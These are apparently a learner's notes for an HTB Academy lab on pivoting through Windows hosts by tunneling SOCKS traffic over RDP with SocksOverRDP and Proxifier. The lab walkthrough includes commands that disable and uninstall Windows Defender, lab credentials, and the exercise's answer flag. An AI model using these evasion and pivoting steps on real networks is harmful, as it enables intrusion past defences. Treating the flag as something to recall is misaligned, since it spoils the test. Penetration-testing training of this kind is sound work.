RDP and SOCKS Tunneling with SocksOverRDP

HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)

Why This Technique

Sometimes an assessment is limited to a Windows-only network with no SSH available for pivoting — this calls for Windows-native tooling instead.

What SocksOverRDP Is

SocksOverRDP uses Dynamic Virtual Channels (DVC), a feature of Windows' Remote Desktop Service.

DVC is normally responsible for tunneling auxiliary data over an RDP connection — e.g. clipboard transfer, audio sharing.
SocksOverRDP repurposes DVC to tunnel arbitrary packets over the RDP connection itself.
Paired with Proxifier (a Windows proxy client) to actually route application traffic through the resulting SOCKS tunnel.
What You Need
SocksOverRDP x64 binaries (from the project's GitHub Releases)
Proxifier Portable (ProxifierPE.zip, from proxifier.com)

Download both to the attack host first, then transfer to targets as needed.

Setup Walkthrough
1. Connect to the first target and load the plugin

Connect via xfreerdp, copy over SocksOverRDPx64.zip, then register the plugin DLL:

regsvr32.exe SocksOverRDP-Plugin.dll
2. RDP into the next hop with the plugin active

Use mstsc.exe to connect to 172.16.5.19 (credentials: victor:pass@123). A prompt confirms the SocksOverRDP plugin is enabled, listening on 127.0.0.1:1080 on the machine you're RDP-ing from.

3. Start the SocksOverRDP server on the far side

Transfer SocksOverRDPx64.zip (or just SocksOverRDP-Server.exe) to 172.16.5.19, and run SocksOverRDP-Server.exe with Administrator privileges.

4. Confirm the SOCKS listener

Back on the foothold machine:

netstat -antb | findstr 1080

Expected output: TCP 127.0.0.1:1080 0.0.0.0:0 LISTENING.

5. Configure Proxifier on the original Windows 10 target

Transfer Proxifier portable to the Windows 10 box (on the 10.129.x.x network) and configure it to forward all traffic to 127.0.0.1:1080. Proxifier will route the traffic through that host/port.

6. Use it

With Proxifier running, launching mstsc.exe now has its traffic routed: Proxifier → 127.0.0.1:1080 → tunneled over RDP → 172.16.5.19 → onward to a further target (e.g. 172.16.6.155) via SocksOverRDP-Server.exe.

Traffic Flow Summary
Windows 10 target (10.129.x.x)
   │  Proxifier routes app traffic to 127.0.0.1:1080
   ▼
SocksOverRDP plugin (local, via DVC over RDP)
   │  tunneled over the RDP session
   ▼
172.16.5.19 (SocksOverRDP-Server.exe running)
   │  forwards onward
   ▼
172.16.6.155 (further internal target)
RDP Performance Considerations

Multiple simultaneous RDP sessions (common while pivoting this way) can feel sluggish. In mstsc.exe, go to the Experience tab and set Performance to Modem to reduce bandwidth/graphics overhead and improve responsiveness.

Quick Command Reference
Command	Purpose
regsvr32.exe SocksOverRDP-Plugin.dll	Load the SocksOverRDP plugin on the local machine
netstat -antb | findstr 1080	Confirm the SOCKS listener is up on 127.0.0.1:1080
SocksOverRDP-Server.exe (run as Admin)	Start the server side on the next-hop target
Key Takeaways
SocksOverRDP is the go-to option when pivoting through a Windows-only chain with RDP as the only available transport.
It repurposes RDP's Dynamic Virtual Channels, a legitimate feature, to carry arbitrary tunneled traffic — a form of living off the land.
Proxifier is the piece that actually directs application traffic (like mstsc.exe itself) into the SocksOverRDP tunnel — SocksOverRDP alone just creates the channel.
The server-side binary (SocksOverRDP-Server.exe) must be run with Administrator privileges on the next hop.
This technique can be chained across multiple RDP hops to reach progressively deeper into a network.
Set RDP Performance to Modem in mstsc.exe's Experience tab if juggling multiple sessions feels sluggish.
My Notes / To Work On

Question 
Use the concepts taught in this section to pivot to the Windows server at 172.16.6.155 (jason:WellConnected123!). Submit the contents of Flag.txt on Jason's Desktop.

I download the "SocksOverRDPx64.zip' and "ProxifierPE.zip"
> wget https://github.com/nccgroup/SocksOverRDP/releases/download/v1.0/SocksOverRDP-x64.zip
> wget https://www.proxifier.com/download/ProxifierPE.zip
> unzip SocksOverRDP-x64.zip
> unzip ProxifierPE.zip


 RDP to initial Windows targe
>  xfreerdp /v:10.129.11.67 /u:htb-student /p:HTB_@cademy_stdnt!

Disable Windows Defender
PS C:\Windows\system32> Set-MpPreference -DisableRealtimeMonitoring $true
PS C:\Windows\system32> Set-MpPreference -DisableArchiveScanning $true
PS C:\Windows\system32> Set-MpPreference -DisableBehaviorMonitoring $true

# Method 1: Copy-paste (easiest)
# - Copy SocksOverRDP-Plugin.dll from host
# - Paste to Windows Desktop
# - Copy SocksOverRDP-Server.exe
# - Copy entire "Proxifier PE" folder

# Run as Administrator (REQUIRED)
# Open PowerShell as Administrator
# Navigate to file location
PS C:\Windows\system32> cd C:\Users\htb-student\Desktop

# Register DLL with system
PS C:\Users\htb-student\Desktop> regsvr32.exe SocksOverRDP-Plugin.dll

# From Windows pivot host, connect to DC
mstsc.exe

# RDP connection details:
# Computer: 172.16.5.19
# User: victor
# Password: pass@123

# On Domain Controller (172.16.5.19)
# First disable Windows Defender
PS C:\Users\htb-student\Desktop> Uninstall-WindowsFeature -Name Windows-Defender
# Transfer SocksOverRDP-Server.exe (copy-paste method)
# Paste file to DC Desktop
cd C:\Users\victor\Desktop
.\SocksOverRDP-Server.exe

# Back on Windows pivot host - verify listener
PS C:\Users\htb-student\Desktop> netstat -antb | findstr 1080
# Expected output:
# TCP    127.0.0.1:1080         0.0.0.0:0              LISTENING

# On Windows pivot host - run as Administrator
cd "C:\Users\htb-student\Desktop\Proxifier PE"
.\Proxifier.exe
# In Proxifier GUI:
1. Profile → Proxy Servers...
2. Add new proxy:
   - Address: 127.0.0.1
   - Port: 1080
   - Protocol: SOCKS Version 4 # you may use 5
   - Authentication: None
3. Click OK

#  RDP to final target through proxy
mstsc.exe
# Computer: 172.16.6.155
# User: jason
# Password: WellConnected123!
# Connect
#  Retrieve flag
# Navigate to Desktop
# Open Flag.txt
# Content: H0pping@roundwithRDP!

